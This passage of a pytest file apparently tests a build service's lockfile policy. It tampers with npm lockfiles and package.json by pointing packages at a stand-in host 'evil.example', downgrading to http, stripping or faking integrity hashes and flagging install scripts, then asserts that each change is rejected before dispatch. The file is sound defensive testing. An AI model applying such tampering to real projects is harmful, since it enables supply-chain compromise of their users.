                meta["resolved"] = "https://evil.example/react.tgz"
                break

    def http_scheme(lock):
        for meta in lock["packages"].values():
            if meta.get("resolved"):
                meta["resolved"] = meta["resolved"].replace("https://", "http://", 1)
                break

    def no_integrity(lock):
        for meta in lock["packages"].values():
            meta.pop("integrity", None)

    def root_mismatch(lock):
        lock["packages"][""]["dependencies"]["react"] = "^0.0.1"

    def bad_integrity_format(lock):
        for meta in lock["packages"].values():
            if meta.get("integrity"):
                meta["integrity"] = "md5-deadbeef"
                break

    def sneaky_install_script(lock):
        for path, meta in lock["packages"].items():
            if path and "fsevents" not in path:
                meta["hasInstallScript"] = True
                break

    for mutate in (evil_host, http_scheme, no_integrity, root_mismatch,
                   bad_integrity_format, sneaky_install_script):
        _assert_policy_rejects(_mutated_files(mutate_lock=mutate))
    _assert_policy_rejects(_mutated_files(drop_lock=True))


def test_github_executor_choke_point_rejects_before_dispatch(gh_settings):
    # Even a hand-built BuildRequest bypassing the service must not dispatch.
    http = FakeHttp()
    executor = GitHubActionsExecutor(http_client=http, poll_interval_s=0.01, timeout_s=30)
    req = _request("sj_policy1")
    req.files = _mutated_files(
        mutate_pkg=lambda p: p["devDependencies"].__setitem__("vite", "https://evil.example/v.tgz"))
    with pytest.raises(BuilderError) as excinfo:
        executor.execute(req)
    assert excinfo.value.code == "invalid_files"
    assert http.calls == []  # zero GitHub API calls: no bundle, no dispatch
